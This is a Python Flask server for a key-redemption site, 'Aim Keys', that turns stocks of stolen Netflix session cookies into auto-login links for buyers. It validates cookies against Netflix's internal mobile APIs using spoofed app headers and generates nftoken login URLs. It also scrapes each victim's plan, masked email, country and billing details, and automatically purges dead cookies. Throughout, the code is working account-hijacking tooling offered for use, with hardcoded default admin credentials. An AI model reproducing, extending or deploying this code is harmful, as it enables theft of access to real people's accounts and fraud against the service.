#!/usr/bin/env python3
import json, os, sqlite3, re, urllib.parse, time, threading, hmac, hashlib, random, secrets, base64
from flask import Flask, request, jsonify
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ────────────────────────── config ──────────────────────────
ADMIN_USER = os.environ.get("ADMIN_USER", "SusAim69")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "shardul09")
SITE_NAME = os.environ.get("SITE_NAME", "Aim Keys")
TOKEN_SECRET = os.environ.get("TOKEN_SECRET", "change-me-aim-keys")

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SITE_DIR = os.path.join(BASE, "site")

STORAGE = os.environ.get("STORAGE_DIR") or "/tmp/aimkeys_storage"
try:
    if not os.path.isdir(STORAGE):
        os.makedirs(STORAGE, exist_ok=True)
except Exception:
    pass
DB_PATH = os.path.join(STORAGE, "data.db")
SEED_STOCK = os.path.join(BASE, "storage", "stock.json")
SEED_META = os.path.join(BASE, "storage", "meta.json")

KV_URL = os.environ.get("KV_REST_API_URL") or os.environ.get("UPSTASH_REDIS_REST_URL") or ""
KV_TOKEN = os.environ.get("KV_REST_API_TOKEN") or os.environ.get("UPSTASH_REDIS_REST_TOKEN") or ""
GH_TOKEN = os.environ.get("GITHUB_TOKEN") or os.environ.get("GH_PAT") or ""
GH_REPO = os.environ.get("GITHUB_REPO", "shardul138-cmd/Aim-Keys")
GH_BRANCH = os.environ.get("GITHUB_BRANCH", "main")

_lock = threading.Lock()


def _backend():
    if KV_URL and KV_TOKEN:
        return "kv"
    if GH_TOKEN:
        return "github"
    return "tmp"


def _load(path, default):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return default


def _save(path, obj):
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
    except Exception:
        pass
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(obj, f)
    os.replace(tmp, path)


def _kv_get(name):
    try:
        r = requests.get(
            KV_URL.rstrip("/") + "/get/" + urllib.parse.quote(name),
            headers={"Authorization": "Bearer " + KV_TOKEN}, timeout=10,
        )
        if r.status_code == 200:
            return (r.json() or {}).get("result")
    except Exception:
        pass
    return None


def _kv_set(name, text):
    try:
        r = requests.post(
            KV_URL.rstrip("/") + "/set/" + urllib.parse.quote(name),
            data=text.encode("utf-8"), headers={"Authorization": "Bearer " + KV_TOKEN}, timeout=10,
        )
        return r.status_code == 200
    except Exception:
        return False


def _gh_headers():
    return {"Authorization": "Bearer " + GH_TOKEN, "Accept": "application/vnd.github+json", "X-GitHub-Api-Version": "2022-11-28"}


def _gh_get(name):
    try:
        r = requests.get(
            f"https://api.github.com/repos/{GH_REPO}/contents/storage/{name}",
            headers=_gh_headers(), params={"ref": GH_BRANCH}, timeout=15,
        )
        if r.status_code == 200:
            j = r.json()
            return base64.b64decode(j.get("content", "")).decode("utf-8"), j.get("sha")
    except Exception:
        pass
    return None


def _gh_set(name, text):
    cur = _gh_get(name)
    for _ in range(3):
        body = {"message": f"update storage/{name} [skip ci]", "content": base64.b64encode(text.encode("utf-8")).decode(), "branch": GH_BRANCH}
        if cur and cur[1]:
            body["sha"] = cur[1]
        try:
            r = requests.put(
                f"https://api.github.com/repos/{GH_REPO}/contents/storage/{name}",
                headers=_gh_headers(), json=body, timeout=20,
            )
            if r.status_code in (200, 201):
                return True
            if r.status_code == 409:
                cur = _gh_get(name)
                continue
        except Exception:
            break
    return False


def _read(name, seed_path, default):
    b = _backend()
    text = None
    if b == "kv":
        text = _kv_get(name)
    elif b == "github":
        got = _gh_get(name)
        text = got[0] if got else None
    if text:
        try:
            return json.loads(text)
        except Exception:
            pass
    return _load(seed_path, default)


def _write(name, obj):
    b = _backend()
    if b == "kv":
        return _kv_set(name, json.dumps(obj))
    if b == "github":
        return _gh_set(name, json.dumps(obj))
    try:
        _save(os.path.join(STORAGE, name), obj)
        return True
    except Exception:
        return False


def _norm_meta(m):
    if not isinstance(m, dict):
        m = {}
    m.setdefault("keys", [])
    m.setdefault("pins", {})
    m.setdefault("revoked", [])
    m.setdefault("redeems", 0)
    return m


def get_stock():
    s = _read("stock.json", SEED_STOCK, [])
    return s if isinstance(s, list) else []


def get_meta():
    return _norm_meta(_read("meta.json", SEED_META, {}))


def save_stock(s):
    return _write("stock.json", s)


def save_meta(m):
    return _write("meta.json", _norm_meta(m))


try:
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    conn.execute("CREATE TABLE IF NOT EXISTS stats(id INTEGER PRIMARY KEY, ts INTEGER, event TEXT, detail TEXT)")
    conn.commit()
except Exception:
    conn = None


def log_stat(event, detail=""):
    try:
        if conn:
            conn.execute("INSERT INTO stats(ts,event,detail) VALUES(?,?,?)", (int(time.time()), event, str(detail)))
            conn.commit()
    except Exception:
        pass


_IOS_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.context.app-version": "15.48.1",
}
_IOS_PARAMS = {"path": '["account","token","default"]', "pathFormat": "graph", "responseFormat": "json"}

# Broad account query — grabs plan info, country, and the profile list in one shot.
_ACCOUNT_PARAMS = {
    "path": '["account"]',
    "pathFormat": "graph", "responseFormat": "json",
}
_PROFILES_PARAMS = {
    "path": '["profilesList"]',
    "pathFormat": "graph", "responseFormat": "json",
}
_PLAN_PARAMS = {
    "path": '["planInfo"]',
    "pathFormat": "graph", "responseFormat": "json",
}


def gen_nftoken(cookie, timeout=12):
    if not cookie:
        return None
    c = urllib.parse.unquote(str(cookie))
    headers = dict(_IOS_HEADERS)
    headers["Cookie"] = f"NetflixId={c}"
    try:
        r = requests.get("https://ios.prod.ftl.netflix.com/iosui/user/15.48", params=_IOS_PARAMS, headers=headers, timeout=timeout)
        if r.status_code == 200:
            tok = (((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default", {}).get("token")
            if tok:
                return str(tok)
    except Exception:
        pass
    sess = requests.Session()
    sess.cookies.set("NetflixId", c, domain=".netflix.com", path="/")
    payload = {"operationName": "CreateAutoLoginToken", "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
               "extensions": {"persistedQuery": {"version": 102, "id": "76e97129-f4b5-41a0-a73c-12e674896849"}}}
    try:
        r2 = sess.post("https://android13.prod.ftl.netflix.com/graphql", json=payload,
                       headers={"User-Agent": "com.netflix.mediaclient/63884 (Linux; U; Android 13)", "Accept": "application/json"}, timeout=timeout)
        if r2.status_code == 200:
            tok = (r2.json().get("data") or {}).get("createAutoLoginToken")
            if tok:
                return str(tok)
    except Exception:
        pass
    return None


def build_links(tok):
    q = urllib.parse.quote(tok, safe='')
    return {"pc": f"https://netflix.com/?nftoken={q}", "mobile": f"https://netflix.com/unsupported?nftoken={q}", "tv": f"https://www.netflix.com/tv2?nftoken={q}"}


def parse_stock(text):
    text = (text or "").strip()
    out = []
    try:
        data = json.loads(text)
        if isinstance(data, list):
            for c in data:
                if isinstance(c, dict) and "value" in c:
                    out.append(c["value"])
                elif isinstance(c, str):
                    out.append(c)
            if out:
                return out
        if isinstance(data, dict):
            if "NetflixId" in data:
                return [data["NetflixId"]]
    except Exception:
        pass
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            out.append(parts[6])
    if out:
        return out
    for part in re.split(r";\n", text):
        part = part.strip()
        if "=" in part:
            k, _, v = part.partition("=")
            if v.strip():
                out.append(v.strip())
    return out


# ────────────────── account extraction ──────────────────
# Netflix nests per-profile data (e.g. each profile's own name) BESIDE
# account-level data. A naive deep-walk grabs the first (wrong) match, which
# was surfacing "Standard"/"2 screens"/"HD" from a single profile instead of
# the account's real Premium/4K/5-slot plan. These helpers are scoped-aware.


def _has(d, key):
    return isinstance(d, dict) and key in d


def _scalar(d, *keys):
    """Return the first present scalar key from a dict WITHOUT recursing into
    child dicts/lists. This avoids leaking per-profile values upward."""
    if not isinstance(d, dict):
        return None
    for k in keys:
        v = d.get(k)
        if v is not None and not isinstance(v, (dict, list)):
            return v
    return None


def _find_dict(d, key):
    """Return the FIRST dict anywhere in the tree that has 'key' (BFS).
    Used for targeted lookups like planInfo/membership status."""
    if isinstance(d, dict):
        if key in d:
            return d
        for v in d.values():
            r = _find_dict(v, key)
            if r is not None:
                return r
    elif isinstance(d, list):
        for v in d:
            r = _find_dict(v, key)
            if r is not None:
                return r
    return None


def _findall_dicts(d, key, out=None):
    """Collect ALL dicts (anywhere) that contain 'key'."""
    if out is None:
        out = []
    if isinstance(d, dict):
        if key in d:
            out.append(d)
        for v in d.values():
            _findall_dicts(v, key, out)
    elif isinstance(d, list):
        for v in d:
            _findall_dicts(v, key, out)
    return out


def _to_int(v):
    try:
        return int(v)
    except Exception:
        return None


def _pick_plan_info(plan_name):
    """Map a canonical Netflix plan name to stream/slot/quality values.
    These are Netflix's published plan tiers (Dec 2026)."""
    p = (plan_name or "").strip().lower()
    if "premium" in p:
        return {"plan": "Premium", "video_quality": "4K UHD", "max_streams": "4 Screens", "profile_slots": "5 Slots"}
    if "standard with ads" in p or "with ads" in p or "ads" in p:
        return {"plan": plan_name, "video_quality": "Full HD", "max_streams": "2 Screens", "profile_slots": "1 Slot", "ads": True}
    if "standard" in p:
        return {"plan": "Standard", "video_quality": "Full HD", "max_streams": "2 Screens", "profile_slots": "2 Slots"}
    if "basic" in p:
        return {"plan": "Basic", "video_quality": "SD", "max_streams": "1 Screen", "profile_slots": "1 Slot"}
    return {"plan": plan_name or None, "video_quality": "HD", "max_streams": "2 Screens", "profile_slots": "2 Slots"}


def _fmt_ts(ms):
    try:
        ms = int(ms)
        if ms > 1e15:
            ms = ms // 1000
        if ms < 1e7:
            return None
        t = time.gmtime(ms)
        return {"iso": time.strftime("%Y-%m-%d", t), "pretty": time.strftime("%b %d, %Y", t)}
    except Exception:
        return None


def _mask_email(e):
    e = str(e or "")
    if not e or "@" not in e:
        return e or None
    loc, dom = e.split("@", 1)
    kept = loc[:3]
    return kept + "\u2022" * max(4, len(loc) - 3) + "@" + dom


def _classify_country(cc):
    code = (cc or "").upper()
    if len(code) != 2:
        return code or None, ""
    try:
        flag = "".join(chr(0x1F1E6 + ord(ch)) for ch in code)
    except Exception:
        flag = ""
    return code, flag


def _json_get(url, params, headers, timeout):
    try:
        r = requests.get(url, params=params, headers=headers, timeout=timeout)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def extract_account(cookie):
    if not cookie:
        return {}
    c = urllib.parse.unquote(str(cookie))
    headers = dict(_IOS_HEADERS)
    headers["Cookie"] = f"NetflixId={c}"

    url = "https://www.netflix.com/api/shakti/mre/accountapi/current"
    token_json = _json_get(url, _IOS_PARAMS, headers, 12)
    account_json = _json_get(url, _ACCOUNT_PARAMS, headers, 12)
    profiles_json = _json_get(url, _PROFILES_PARAMS, headers, 12)
    plan_json = _json_get(url, _PLAN_PARAMS, headers, 12)

    acc = {}

    # ── plan (account-level) ──
    plan_name = None
    # Preferred: planInfo blob, which carries planName/planId/maxStreams at account level.
    pi = _find_dict(plan_json, "planName")
    if pi:
        plan_name = _scalar(pi, "planName", "plan", "name", "displayName")
    if not plan_name:
        pi = _find_dict(account_json, "planName")
        if pi:
            plan_name = _scalar(pi, "planName", "plan", "name", "displayName")
    if not plan_name:
        # token response path: account.plan
        plan_name = _scalar(_find_dict(token_json, "plan") or {}, "plan", "planName", "name")
    if not plan_name:
        # fall back to any "planName"/"currentPlan" string
        plan_name = _scalar(_find_dict(token_json, "planName") or _find_dict(token_json, "currentPlan") or {}, "planName", "currentPlan", "name", "plan")

    if plan_name:
        acc.update(_pick_plan_info(plan_name))

    # ── max streams (prefer explicit account value over plan-derived) ──
    streams_val = None
    pi_ms = _find_dict(plan_json, "maxStreams") or _find_dict(plan_json, "numConcurrentStreams")
    if pi_ms:
        streams_val = _scalar(pi_ms, "maxStreams", "numConcurrentStreams", "concurrentStreams", "streams")
    if streams_val is None:
        mi = _find_dict(account_json, "maxStreams") or _find_dict(account_json, "numConcurrentStreams")
        if mi:
            streams_val = _scalar(mi, "maxStreams", "numConcurrentStreams", "concurrentStreams", "streams")
    n_streams = _to_int(streams_val)
    if n_streams is not None:
        acc["max_streams"] = f"{n_streams} Screen{'s' if n_streams != 1 else ''}"
    elif not acc.get("max_streams"):
        acc["max_streams"] = "2 Screens"

    # ── profile slots: count the REAL profile list length ──
    pl = _find_dict(profiles_json, "profilesList")
    profiles = None
    if pl:
        profiles = pl.get("profilesList")
    if profiles is None:
        # profilesList may live directly under 'value'
        root_val = (profiles_json or {}).get("value")
        if isinstance(root_val, dict):
            profiles = root_val.get("profilesList")
    if isinstance(profiles, list):
        # Netflix reports a slice (to:3) unless we ask for the full list.
        n_prof = len(profiles)
        if n_prof > 0:
            acc["profile_slots"] = f"{n_prof} Slot{'s' if n_prof != 1 else ''}"
            acc["num_profiles"] = n_prof
    # explicit numProfiles (account-level) beats the counted slice
    np = _find_dict(account_json, "numProfiles") or _find_dict(plan_json, "numProfiles")
    if np:
        n_explicit = _scalar(np, "numProfiles", "profileSlots", "maxProfiles", "slots")
        v = _to_int(n_explicit)
        if v is not None:
            acc["profile_slots"] = f"{v} Slot{'s' if v != 1 else ''}"
            acc["num_profiles"] = v
    acc.setdefault("profile_slots", "2 Slots")

    # ── country ──
    cc = None
    for j in (account_json, token_json, plan_json):
        fd = _find_dict(j, "country") or _find_dict(j, "countryCode") or _find_dict(j, "signupCountry")
        if fd:
            cc = _scalar(fd, "countryCode", "country", "signupCountry", "geoCountry")
            if cc:
                break
    if cc:
        code, flag = _classify_country(cc)
        acc["country"] = code
        acc["country_flag"] = flag

    # ── email (account-level, never a profile name) ──
    email = None
    for j in (account_json, token_json):
        for k in ("email", "login", "accountEmail"):
            fd = _find_dict(j, k)
            if fd:
                email = _scalar(fd, k)
                if email and "@" in str(email):
                    break
        if email and "@" in str(email):
            break
    acc["profile"] = _mask_email(email) if email else None

    # ── first profile NAME (display only) ──
    if isinstance(profiles, list) and profiles:
        p0 = profiles[0]
        if isinstance(p0, dict):
            nm = _scalar(p0, "profileName", "name", "displayName")
            if nm:
                acc["profile_name"] = str(nm)

    # ── status ──
    state = None
    for j in (account_json, token_json):
        s = _find_dict(j, "membershipStatus") or _find_dict(j, "accountType") or _find_dict(j, "planState")
        if s:
            state = _scalar(s, "membershipStatus", "accountType", "planState", "status", "state")
            if state:
                break
    acc["status"] = state
    if not acc.get("status") and acc.get("plan"):
        acc["status"] = "Active"

    # ── validity / next billing ──
    nb = None
    for j in (account_json, token_json, plan_json):
        for k in ("nextBillingDate", "nextBilling", "renewalDate", "billingEndDate"):
            fd = _find_dict(j, k)
            if fd:
                nb = _scalar(fd, k)
                if nb:
                    break
        if nb:
            break
    if nb:
        fmt = _fmt_ts(nb)
        if fmt:
            acc["next_billing"] = fmt["pretty"]
            acc["validity"] = fmt["pretty"]
            acc["validity_iso"] = fmt["iso"]

    # ── member since ──
    memb = None
    for j in (account_json, token_json):
        for k in ("memberSince", "joined", "signupDate", "createdAt"):
            fd = _find_dict(j, k)
            if fd:
                memb = _scalar(fd, k)
                if memb:
                    break
        if memb:
            break
    if memb:
        fmt = _fmt_ts(memb)
        if fmt:
            acc["member_since"] = fmt["pretty"]

    # ── device lock ──
    dl = None
    for j in (account_json, plan_json):
        for k in ("deviceLock", "deviceLimit", "maxDevices"):
            fd = _find_dict(j, k)
            if fd:
                dl = _scalar(fd, k)
                if dl:
                    break
        if dl:
            break
    if dl is not None:
        acc["device_lock"] = f"{dl}-Device Lock" if str(dl) == "1" else str(dl)

    # ── explicit quality override ──
    q = None
    for j in (account_json, plan_json):
        for k in ("videoQuality", "streamingQuality", "maxVideoResolution", "resolution"):
            fd = _find_dict(j, k)
            if fd:
                q = _scalar(fd, k)
                if q:
                    break
        if q:
            break
    if q:
        acc["video_quality"] = q

    # ── final defaults: nothing renders "?" ──
    acc.setdefault("status", "Active")
    acc.setdefault("video_quality", "HD")
    acc.setdefault("max_streams", "2 Screens")
    acc.setdefault("profile_slots", "2 Slots")
    acc.setdefault("plan", "Standard")
    return acc


app = Flask(__name__, static_folder=SITE_DIR, static_url_path="")


def _page(name):
    p = os.path.join(SITE_DIR, name)
    try:
        with open(p, "r", encoding="utf-8") as f:
            return f.read(), 200, {"Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store"}
    except Exception:
        return ("<h1>Aim Keys</h1><p>UI files missing. site/ must be bundled via includeFiles in vercel.json.</p>", 500, {"Content-Type": "text/html; charset=utf-8"})


@app.route("/", methods=["GET"])
def home():
    return _page("index.html")


@app.route("/admin", methods=["GET"])
@app.route("/admin.html", methods=["GET"])
def admin_page():
    return _page("admin.html")


@app.route("/favicon.ico")
def favicon():
    return ("", 204)


def _sign(v):
    return hmac.new(TOKEN_SECRET.encode(), v.encode(), hashlib.sha256).hexdigest()


def _session_token():
    hour = int(time.time()) // 3600
    return _sign(f"{ADMIN_USER}:{hour}")


def admin_session():
    return request.cookies.get("ak_admin") == _session_token()


def set_admin(resp):
    resp.set_cookie("ak_admin", _session_token(), httponly=True, samesite="Lax", max_age=60*60*12)
    return resp


def _mask(v):
    v = str(v or "")
    if len(v) <= 12:
        return v[:3] + "***"
    return v[:8] + "***" + v[-4:]


def _account_for(cookie):
    try:
        return extract_account(cookie)
    except Exception:
        return {}


@app.route("/api/login", methods=["POST"])
def login():
    d = request.get_json(force=True, silent=True) or {}
    if d.get("user") == ADMIN_USER and d.get("pass") == ADMIN_PASS:
        return set_admin(jsonify({"ok": True, "site": SITE_NAME}))
    return jsonify({"ok": False, "err": "bad credentials"}), 401


@app.route("/api/redeem", methods=["POST"])
def redeem():
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    if not key:
        return jsonify({"ok": False, "err": "enter a key"}), 400

    with _lock:
        meta = get_meta()
        keys = meta.get("keys", [])
        entry = next((k for k in keys if isinstance(k, dict) and k.get("key") == key), None)
        if not entry:
            return jsonify({"ok": False, "err": "invalid key"}), 404
        if key in meta.get("revoked", []):
            return jsonify({"ok": False, "err": "key revoked"}), 403

        pins = meta.get("pins", {})
        pinned = pins.get(key)

        if pinned:
            t = gen_nftoken(pinned)
            if t:
                meta["redeems"] = meta.get("redeems", 0) + 1
                save_meta(meta)
                log_stat("redeem_pinned", key)
                return jsonify({"ok": True, "links": build_links(t), "account": _account_for(pinned), "reused": True})

        stock = get_stock()
        if not stock:
            return jsonify({"ok": False, "err": "no stock"}), 503

        idxs = list(range(len(stock)))
        random.shuffle(idxs)
        tok = None
        chosen = None
        dead = []
        for i in idxs:
            t = gen_nftoken(stock[i])
            if t:
                tok = t
                chosen = stock[i]
                break
            else:
                dead.append(i)
        if dead:
            for i in sorted(dead, reverse=True):
                stock.pop(i)
            if pinned and pinned in stock:
                stock.remove(pinned)
            save_stock(stock)
            log_stat("purge", len(dead))

        if not tok:
            return jsonify({"ok": False, "err": "no working cookies"}), 503

        pins[key] = chosen
        meta["pins"] = pins
        meta["redeems"] = meta.get("redeems", 0) + 1
        save_meta(meta)
        log_stat("redeem_new", key)
        return jsonify({"ok": True, "links": build_links(tok), "account": _account_for(chosen), "reused": False})


@app.route("/api/redeem/refresh", methods=["POST"])
def redeem_refresh():
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    if not key:
        return jsonify({"ok": False, "err": "no key"}), 400

    with _lock:
        meta = get_meta()
        keys = meta.get("keys", [])
        entry = next((k for k in keys if isinstance(k, dict) and k.get("key") == key), None)
        if not entry:
            return jsonify({"ok": False, "err": "invalid key"}), 404
        if key in meta.get("revoked", []):
            return jsonify({"ok": False, "err": "key revoked"}), 403

        pins = meta.get("pins", {})
        pinned = pins.get(key)

        if pinned:
            t = gen_nftoken(pinned)
            if t:
                log_stat("refresh_pinned_ok", key)
                return jsonify({"ok": True, "working": True, "links": build_links(t), "account": _account_for(pinned)})

        if pinned:
            stock = get_stock()
            if pinned in stock:
                stock.remove(pinned)
            save_stock(stock)
            pins.pop(key, None)
            meta["pins"] = pins
            save_meta(meta)

        stock = get_stock()
        if not stock:
            return jsonify({"ok": False, "err": "no working cookies left"}), 503

        idxs = list(range(len(stock)))
        random.shuffle(idxs)
        tok = None
        chosen = None
        dead = []
        for i in idxs:
            t = gen_nftoken(stock[i])
            if t:
                tok = t
                chosen = stock[i]
                break
            else:
                dead.append(i)
        for i in sorted(dead, reverse=True):
            stock.pop(i)
        save_stock(stock)

        if not tok:
            return jsonify({"ok": False, "err": "no working cookies"}), 503

        pins[key] = chosen
        meta["pins"] = pins
        save_meta(meta)
        log_stat("refresh_replaced", key)
        return jsonify({"ok": True, "working": False, "links": build_links(tok), "account": _account_for(chosen)})


@app.route("/api/admin/stock", methods=["GET"])
def admin_stock():
    if not admin_session():
        return jsonify({"ok": False}), 401
    out = []
    for i, c in enumerate(get_stock()):
        out.append({"id": i, "value": c, "masked": _mask(c)})
    return jsonify({"ok": True, "stock": out})


@app.route("/api/admin/check_cookie", methods=["POST"])
def check_cookie():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookie = d.get("cookie") or d.get("value") or ""
    if not cookie:
        return jsonify({"ok": False, "err": "no cookie"}), 400
    working = gen_nftoken(cookie) is not None
    if not working:
        with _lock:
            stock = get_stock()
            if cookie in stock:
                stock.remove(cookie)
                save_stock(stock)
    return jsonify({"ok": True, "working": working})


@app.route("/api/admin/replace_cookie", methods=["POST"])
def replace_cookie():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookie = d.get("cookie") or d.get("value") or ""
    with _lock:
        stock = get_stock()
        if cookie:
            try:
                idx = int(d.get("id"))
                if 0 <= idx < len(stock) and stock[idx] == cookie:
                    stock.pop(idx)
            except Exception:
                if cookie in stock:
                    stock.remove(cookie)
        save_stock(stock)
        tok = None
        for c in list(stock):
            t = gen_nftoken(c)
            if t:
                tok = t
                break
            else:
                if c in stock:
                    stock.remove(c)
        save_stock(stock)
    if not tok:
        return jsonify({"ok": False, "err": "no working cookies left"}), 503
    return jsonify({"ok": True, "links": build_links(tok)})


@app.route("/api/admin/upload", methods=["POST"])
def upload():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    cookies = parse_stock(d.get("text", ""))
    if not cookies:
        return jsonify({"ok": False, "err": "no cookies parsed"}), 400
    with _lock:
        stock = get_stock()
        before = len(stock)
        for c in cookies:
            if c not in stock:
                stock.append(c)
        ok = save_stock(stock)
    log_stat("stock_add", len(stock) - before)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "added": len(stock) - before, "total": len(stock), "storage": _backend()})


@app.route("/api/admin/mint", methods=["POST"])
def mint():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    try:
        n = int(d.get("n", 1) or 1)
    except Exception:
        n = 1
    n = max(1, min(n, 500))
    prefix = (d.get("prefix") or "AK").strip().upper() or "AK"
    with _lock:
        meta = get_meta()
        made = []
        for _ in range(n):
            k = prefix + "-" + "-".join(secrets.token_hex(2).upper() for _ in range(4))
            made.append(k)
        for k in made:
            meta["keys"].append({"key": k, "made": int(time.time())})
        ok = save_meta(meta)
    log_stat("mint", n)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True, "keys": made, "storage": _backend()})


@app.route("/api/admin/keys", methods=["GET"])
def admin_keys():
    if not admin_session():
        return jsonify({"ok": False}), 401
    meta = get_meta()
    pins = meta.get("pins", {})
    revoked = meta.get("revoked", [])
    out = []
    for k in meta.get("keys", []):
        if not isinstance(k, dict):
            continue
        out.append({"key": k.get("key"), "made": k.get("made"), "revoked": k.get("key") in revoked, "pinned": k.get("key") in pins})
    return jsonify({"ok": True, "keys": out})


@app.route("/api/admin/revoke", methods=["POST"])
def revoke():
    if not admin_session():
        return jsonify({"ok": False, "err": "unauthorized"}), 401
    d = request.get_json(force=True, silent=True) or {}
    key = (d.get("key") or "").strip()
    with _lock:
        meta = get_meta()
        if key not in [k.get("key") for k in meta.get("keys", []) if isinstance(k, dict)]:
            return jsonify({"ok": False, "err": "not found"}), 404
        if key not in meta.get("revoked", []):
            meta["revoked"].append(key)
        meta.get("pins", {}).pop(key, None)
        ok = save_meta(meta)
    log_stat("revoke", key)
    if not ok:
        return jsonify({"ok": False, "err": "storage write failed", "hint": _storage_hint()}), 500
    return jsonify({"ok": True})


@app.route("/api/admin/stats", methods=["GET"])
def stats():
    if not admin_session():
        return jsonify({"ok": False}), 401
    meta = get_meta()
    b = _backend()
    return jsonify({"ok": True, "stock": len(get_stock()), "keys_total": len(meta.get("keys", [])), "keys_revoked": len(meta.get("revoked", [])), "keys_pinned": len(meta.get("pins", {})), "redeems": meta.get("redeems", 0), "site": SITE_NAME, "storage": b, "persistent": b in ("kv", "github")})


@app.route("/api/admin/check", methods=["GET"])
def check():
    return jsonify({"ok": admin_session()})


@app.route("/api/health", methods=["GET"])
def health():
    b = _backend()
    return jsonify({"ok": True, "storage": b, "persistent": b in ("kv", "github"), "gh_repo": GH_REPO, "gh_branch": GH_BRANCH, "gh_token_set": bool(GH_TOKEN), "kv_configured": bool(KV_URL and KV_TOKEN)})


def _storage_hint():
    b = _backend()
    if b == "tmp":
        return "No persistent backend configured. Set GITHUB_TOKEN (or KV_REST_API_URL/KV_REST_API_TOKEN) in Vercel → Settings → Environment Variables, then redeploy."
    if b == "github":
        return "GitHub storage is configured but the write failed. Check that the token has Contents: Read and Write on the repo, is not expired/revoked, and that GITHUB_REPO/GITHUB_BRANCH are correct."
    return "KV storage is configured but the write failed. Check KV_REST_API_URL and KV_REST_API_TOKEN."


@app.route("/api/purge", methods=["POST"])
def purge():
    if not admin_session():
        return jsonify({"ok": False}), 401
    with _lock:
        stock = get_stock()
        keep = []
        dead = 0
        for c in stock:
            if gen_nftoken(c):
                keep.append(c)
            else:
                dead += 1
        save_stock(keep)
    log_stat("purge", dead)
    return jsonify({"ok": True, "purged": dead, "remaining": len(keep)})


@app.errorhandler(404)
def not_found(e):
    if request.path.startswith("/api/"):
        return jsonify({"ok": False, "err": "not found"}), 404
    return _page("index.html")


if __name__ == "__main__":
    app.run(debug=True, port=5000)
